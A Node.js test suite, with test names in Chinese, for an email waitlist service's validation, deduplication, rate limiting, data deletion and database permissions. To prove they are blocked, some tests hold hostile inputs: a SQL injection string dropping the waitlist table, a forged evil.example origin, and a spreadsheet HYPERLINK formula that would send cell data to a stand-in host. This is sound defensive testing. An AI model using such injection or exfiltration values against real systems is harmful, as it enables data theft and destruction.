import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { readFile, stat } from 'node:fs/promises';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import postgres from 'postgres';
import { clean, valid } from '../src/email.js';
import { stack } from './stack.mjs';

let s;
before(async () => { s = await stack([4411, 4412]); });
after(() => s?.stop());
const list = async (site) => (await s.own[site]`select email from waitlist order by email`).map((r) => r.email);
const wipe = () => Promise.all(['openwhy', 'opensaid'].map((x) => s.own[x]`delete from waitlist`));

test('Email 格式：該收的收，該擋的擋', () => {
  for (const x of ['a@b.co', 'Ming.Lin+job@Example.com.tw', 'ａｂｃ＠ｅｘａｍｐｌｅ．ｃｏｍ', ' me@example.com ', 'x_1@a-b.io']) assert.ok(valid(clean(x)), x);
  for (const x of ['', 'a', 'a@b', '@b.com', 'a b@c.com', 'a@@b.com', 'a@b..com', 'a.@b.com', '=1+1@b.com', 'a@-b.com', 'a@b.com,c@d.com', `${'x'.repeat(65)}@b.com`, `a@${'b'.repeat(250)}.com`, null, 5, {}]) assert.ok(!valid(clean(x)), String(x));
});

test('AC1、AC2：登記一筆；大小寫、全形、重複登記都只有一筆，回應相同', async () => {
  await wipe();
  const a = await s.send('openwhy', 'notify', { email: 'Mei@Example.com' });
  const b = await s.send('openwhy', 'notify', { email: ' mei@example.com ', place: 'price' });
  const c = await s.send('openwhy', 'notify', { email: 'ｍｅｉ＠example.com' });
  assert.deepEqual([a, b, c], Array(3).fill({ status: 200, ok: true }));
  assert.deepEqual(await list('openwhy'), ['mei@example.com']);
  assert.deepEqual(await list('opensaid'), []);
});

test('網頁收得下的 Email，資料庫也收得下（兩邊同一條規則）', async () => {
  await wipe();
  const good = ["o'neil+job@example.co.uk", 'x_1@a-b.io', 'a&b=c~d@example.com', '_a.b-c@sub.example.com', '9@xn--fiqs8s.example.com', 'a@b.xn--p1ai'];
  for (const email of good) assert.deepEqual(await s.send('openwhy', 'notify', { email }), { status: 200, ok: true }, email);
  assert.equal((await list('openwhy')).length, good.length);
});

test('同時送出同一個 Email 也只有一筆', async () => {
  await wipe();
  const all = await Promise.all(Array.from({ length: 12 }, () => s.send('opensaid', 'notify', { email: 'same@example.com' })));
  assert.ok(all.every((r) => r.status === 200));
  assert.deepEqual(await list('opensaid'), ['same@example.com']);
});

test('AC5：取消真的刪掉，只刪那一筆；沒登記過的回應相同', async () => {
  await wipe();
  await s.send('openwhy', 'notify', { email: 'keep@example.com' });
  await s.send('openwhy', 'notify', { email: 'gone@example.com' });
  const a = await s.send('openwhy', 'forget', { email: 'GONE@example.com' }), b = await s.send('openwhy', 'forget', { email: 'never@example.com' });
  assert.deepEqual(a, { status: 200, ok: true });
  assert.deepEqual(a, b);
  assert.deepEqual(await list('openwhy'), ['keep@example.com']);
});

test('AC6：到期的刪，差一點的不動（走真的排程入口）', async () => {
  await wipe();
  const q = s.own.openwhy, put = (e, made, told) => q`insert into waitlist (email, place, notice, created_at, notified_at) values (${e}, 'price', '2026-12-27', now() - ${made}::text::interval, now() - ${told}::text::interval)`;
  await put('year-over@example.com', '12 months 1 minute', null);
  await put('year-almost@example.com', '11 months 27 days', null);
  await put('told-over@example.com', '40 days', '30 days 1 minute');
  await put('told-almost@example.com', '40 days', '29 days 23 hours');
  const r = await fetch(`${s.sites.openwhy.url}/cdn-cgi/handler/scheduled`);
  assert.equal(r.status, 200);
  assert.deepEqual(await list('openwhy'), ['told-almost@example.com', 'year-almost@example.com']);
});

test('AC7：不該收的都擋下，而且沒有寫入', async () => {
  await wipe();
  const ok = { email: 'bad@example.com' }, no = async (want, ...a) => assert.equal((await s.send('openwhy', 'notify', ...a)).status, want, JSON.stringify(a).slice(0, 120));
  await no(403, { ...ok, token: undefined });
  await no(403, { ...ok, token: 'fake' });
  await no(403, { ...ok, token: { a: 1 } });
  await no(403, { ...ok, token: `real-${'x'.repeat(2100)}` });
  await no(413, { ...ok, more: 'x'.repeat(5000) });
  await no(403, ok, { headers: { origin: 'https://evil.example' } });
  await no(415, ok, { headers: { 'content-type': 'text/plain' } });
  await no(400, { ...ok, place: 'elsewhere' });
  await no(400, { ...ok, notice: "x'; drop table waitlist" });
  for (const raw of ['', 'null', '[]', '"x"', '{']) await no(400, ok, { raw });
  assert.equal((await fetch(`${s.sites.openwhy.url}/api/notify`)).status, 405);
  // 沒有 content-length 的大內容，也不能整包收下
  const r = await fetch(`${s.sites.openwhy.url}/api/notify`, { method: 'POST', duplex: 'half', headers: { origin: s.sites.openwhy.url, 'content-type': 'application/json', 'cf-connecting-ip': '10.9.9.9' }, body: new ReadableStream({ pull(c) { this.n = (this.n ?? 0) + 1; if (this.n > 50) c.close(); else c.enqueue(new Uint8Array(1000).fill(32)); } }) });
  assert.equal(r.status, 413);
  assert.deepEqual(await list('openwhy'), []);
});

test('AC7：驗證碼用過一次就不能再用', async () => {
  await wipe();
  assert.equal((await s.send('openwhy', 'notify', { email: 'one@example.com', token: 'real-once' })).status, 200);
  assert.equal((await s.send('openwhy', 'notify', { email: 'two@example.com', token: 'real-once' })).status, 403);
  assert.deepEqual(await list('openwhy'), ['one@example.com']);
});

test('AC7：同一來源每分鐘 5 次；IPv6 同一段算同一個；別的來源不受影響', async () => {
  await wipe();
  const go = async (ips) => (await ips.reduce(async (l, ip, i) => [...(await l), (await s.send('openwhy', 'notify', { email: `n${i}@example.com` }, { ip })).status], Promise.resolve([])));
  assert.deepEqual(await go(Array(7).fill('203.0.113.7')), [200, 200, 200, 200, 200, 429, 429]);
  assert.deepEqual(await go(['203.0.113.8']), [200]);
  assert.deepEqual(await go(['2001:db8:1:2::1', '2001:db8:1:2:aaaa::9', '2001:db8:1:2:b::', '2001:db8:1:2:c::1', '2001:db8:1:2:d::1', '2001:db8:1:2:e::1', '2001:db8:1:3::1']), [200, 200, 200, 200, 200, 429, 200]);
});

test('AC3、AC9：檢查服務或資料庫壞掉時回 503，紀錄只有代碼、沒有 Email', async () => {
  await wipe();
  s.turnstile('down');
  assert.equal((await s.send('openwhy', 'notify', { email: 'secret-one@example.com' })).status, 503);
  s.turnstile('secret');
  assert.equal((await s.send('openwhy', 'notify', { email: 'secret-one@example.com' })).status, 503);
  s.turnstile('ok');
  await s.own.openwhy`alter table waitlist add constraint broken check (email <> 'secret-two@example.com')`;
  assert.deepEqual(await s.send('openwhy', 'notify', { email: 'secret-two@example.com' }), { status: 503, error: 'down' });
  await s.own.openwhy`alter table waitlist drop constraint broken`;
  await new Promise((r) => setTimeout(r, 300));
  assert.match(s.logs.openwhy, /turnstile-500/);
  assert.match(s.logs.openwhy, /turnstile-setup/);
  assert.match(s.logs.openwhy, /23514/);
  assert.ok(!/@example\.com/i.test(s.logs.openwhy + s.logs.opensaid), '紀錄裡出現 Email');
});

test('AC8：一站的密鑰進不了另一站；網站的帳號讀不到名單', async () => {
  const cross = new URL(s.sites.openwhy.web); cross.pathname = '/opensaid';
  const a = postgres(cross.href, { max: 1 });
  await assert.rejects(a`select 1`, (e) => e.code === '42501');
  await a.end();
  const wrong = new URL(s.sites.opensaid.web); wrong.password = new URL(s.sites.openwhy.web).password;
  const b = postgres(wrong.href, { max: 1 });
  await assert.rejects(b`select 1`, (e) => e.code === '28P01');
  await b.end();
  const web = postgres(s.sites.openwhy.web, { max: 1 });
  for (const q of ['select * from waitlist', "insert into waitlist values ('x@example.com','price','2026-12-27')", 'delete from waitlist', 'drop table waitlist']) await assert.rejects(web.unsafe(q), (e) => e.code === '42501', q);
  await web.end();
});

test('AC6：寄完通知後標記名單，之後才登記的不算；標過的 30 天後會刪', async () => {
  await wipe();
  await s.send('openwhy', 'notify', { email: 'told@example.com' });
  const run = (...a) => promisify(execFile)('node', [fileURLToPath(new URL('../admin.mjs', import.meta.url)), 'openwhy', ...a], { env: { ...process.env, NOTIFY_ADMIN_URL: s.sites.openwhy.admin } }).then((r) => r.stdout, (e) => e.stderr);
  const file = path.join(s.tmp, 'sent.csv');
  await run('export', file);
  await s.send('openwhy', 'notify', { email: 'late@example.com' });
  assert.match(await run('notified', file), /檔案裡 1 人，這次標記 1 人/);
  await s.own.openwhy`update waitlist set notified_at = notified_at - interval '31 days'`;
  await fetch(`${s.sites.openwhy.url}/cdn-cgi/handler/scheduled`);
  assert.deepEqual(await list('openwhy'), ['late@example.com']);
});

test('網站密鑰外洩時，也塞不進會變成試算表公式的內容', async () => {
  await wipe();
  const web = postgres(s.sites.openwhy.web, { max: 1 });
  for (const bad of ['=hyperlink("http://x.invalid/?"&a3,"x")@x', '+1@example.com', 'a,b@example.com', 'a@example.com\n=1+1']) await assert.rejects(web`select notify_add(${bad}, 'price', '2026-12-27')`, (e) => e.code === '23514', bad);
  await web.end();
});

test('帳號權限給太大時（例如用 Neon 主控台建立），建表會整份取消', async () => {
  const root = s.sites.openwhy.admin, top = postgres(root, { max: 1 });
  await top.unsafe('create database wide'); await top.unsafe("create role wide_web login password 'x'"); await top.unsafe('grant pg_read_all_data to wide_web');
  await top.end();
  const u = new URL(root); u.pathname = '/wide';
  const own = postgres(u.href, { max: 1, onnotice: () => {} });
  const schema = (await readFile(new URL('../schema.sql', import.meta.url), 'utf8')).replaceAll('notify_web', 'wide_web');
  await assert.rejects(own.unsafe(schema), /已全部取消/);
  await own.unsafe('rollback');
  assert.equal((await own`select to_regclass('public.waitlist') as t`)[0].t, null);
  await own.end();
});

test('測試網站：真的 Email 在驗證和寫入之前就擋下', async () => {
  const { default: worker } = await import('../src/worker.js');
  const go = (email, path = 'notify') => worker.fetch(new Request(`https://t.example/api/${path}`, { method: 'POST', headers: { origin: 'https://t.example', 'content-type': 'application/json' }, body: JSON.stringify({ email, place: 'price', notice: '2026-12-27' }) }), { TEST: '1', TURNSTILE_SECRET: 'x', LIMITER: { idFromName: (n) => (assert.match(n, /^[0-9a-f]{64}$/), n), get: () => ({ fetch: async () => new Response(null, { status: 204 }) }) } }).then(async (r) => (await r.json()).error);
  for (const bad of ['me@gmail.com', 'me@example.com.evil.tw', 'me@notexample.com']) for (const p of ['notify', 'forget']) assert.equal(await go(bad, p), 'test', bad);
  assert.equal(await go('me@example.com'), 'human'); // 通過這一關，停在下一關
});

test('限流：停 13 秒再送也不會重新計算（計數器閒置會被回收）', async () => {
  const go = async () => (await s.send('opensaid', 'notify', { email: 'idle@example.com' }, { ip: '198.51.100.9' })).status;
  for (let i = 0; i < 5; i++) assert.equal(await go(), 200);
  await new Promise((r) => setTimeout(r, 13000));
  assert.equal(await go(), 429);
});

test('限流：一分鐘過後就放行，被擋的不會讓等待變長，清掉後什麼都不留', async (t) => {
  const { Limiter } = await import('../src/worker.js');
  t.mock.timers.enable({ apis: ['Date'], now: 1e12 });
  const alarms = [], m = new Map(), l = new Limiter({ storage: { get: async (k) => m.get(k), put: async (k, v) => { m.set(k, v); }, setAlarm: async (at) => { alarms.push(at - 1e12); }, deleteAll: async () => m.clear() } });
  const go = async () => (await l.fetch(new Request('https://limiter/?max=5'))).status, seen = [];
  for (let i = 0; i < 7; i++) seen.push(await go());
  assert.deepEqual(seen, [204, 204, 204, 204, 204, 429, 429]);
  t.mock.timers.tick(59000); assert.equal(await go(), 429);
  t.mock.timers.tick(1001); assert.equal(await go(), 204);
  assert.deepEqual(alarms, [61000, 61000, 61000, 61000, 61000, 121001], '放行才排清除時間，被擋的不會延後');
  await l.alarm(); assert.equal(m.size, 0);
});

test('連線：不是本機就一定加密並驗證憑證，不管網址怎麼寫', async () => {
  const { connect } = await import('../src/worker.js');
  for (const q of ['', '?sslmode=require&channel_binding=require', '?sslmode=prefer', '?sslmode=disable']) {
    const o = connect(`postgres://u:p@ep-x-pooler.ap-southeast-1.aws.neon.tech/db${q}`).options;
    assert.equal(o.ssl, 'verify-full', q);
    assert.notEqual(o.channel_binding, 'require', q);
  }
  assert.equal(connect('postgres://u:p@127.0.0.1:5432/db').options.ssl, false);
});

test('設定：不留請求紀錄（裡面有 IP）；部署前會重建並檢查', async () => {
  for (const x of ['openwhy', 'opensaid']) {
    const c = await readFile(new URL(`../wrangler.${x}.jsonc`, import.meta.url), 'utf8');
    assert.match(c, /"invocation_logs": false/);
    const { env, ...live } = JSON.parse(c.replace(/^\s*\/\/.*$/gm, '').replace(/ \/\/ .*$/gm, ''));
    assert.equal(live.vars, undefined, '正式站不能帶測試標記，否則會拒收所有真的 Email');
    assert.equal(live.assets.directory, `../${x}/dist`);
    assert.deepEqual([env.test.vars.TEST, env.test.assets.directory, env.test.routes, env.test.name], ['1', `../${x}/dist-test`, [], `${x}-test`]);
    assert.equal(env.test.durable_objects.bindings[0].name, live.durable_objects.bindings[0].name);
    assert.ok(c.includes(`run build && node ready.mjs ${x}`));
  }
});

test('AC14：看人數與匯出；連錯站會擋、檔案不覆蓋、只有自己能讀', async () => {
  await wipe();
  await s.send('openwhy', 'notify', { email: 'a@example.com' });
  await s.send('openwhy', 'notify', { email: 'b@example.com', place: 'price' });
  const run = (args, site = 'openwhy') => promisify(execFile)('node', [fileURLToPath(new URL('../admin.mjs', import.meta.url)), ...args], { env: { ...process.env, NOTIFY_ADMIN_URL: s.sites[site].admin } }).then((r) => r.stdout, (e) => e.stderr);
  assert.match(await run(['openwhy', 'count']), /openwhy：2 人/);
  assert.match(await run(['opensaid', 'count']), /不是 opensaid 的/);
  const file = path.join(s.tmp, 'list.csv');
  assert.match(await run(['openwhy', 'export', file]), /匯出 2 筆/);
  assert.match(await readFile(file, 'utf8'), /"a@example\.com","practice","\d{4}-/);
  assert.equal((await stat(file)).mode & 0o777, 0o600);
  assert.match(await run(['openwhy', 'export', file]), /沒有覆蓋/);
});
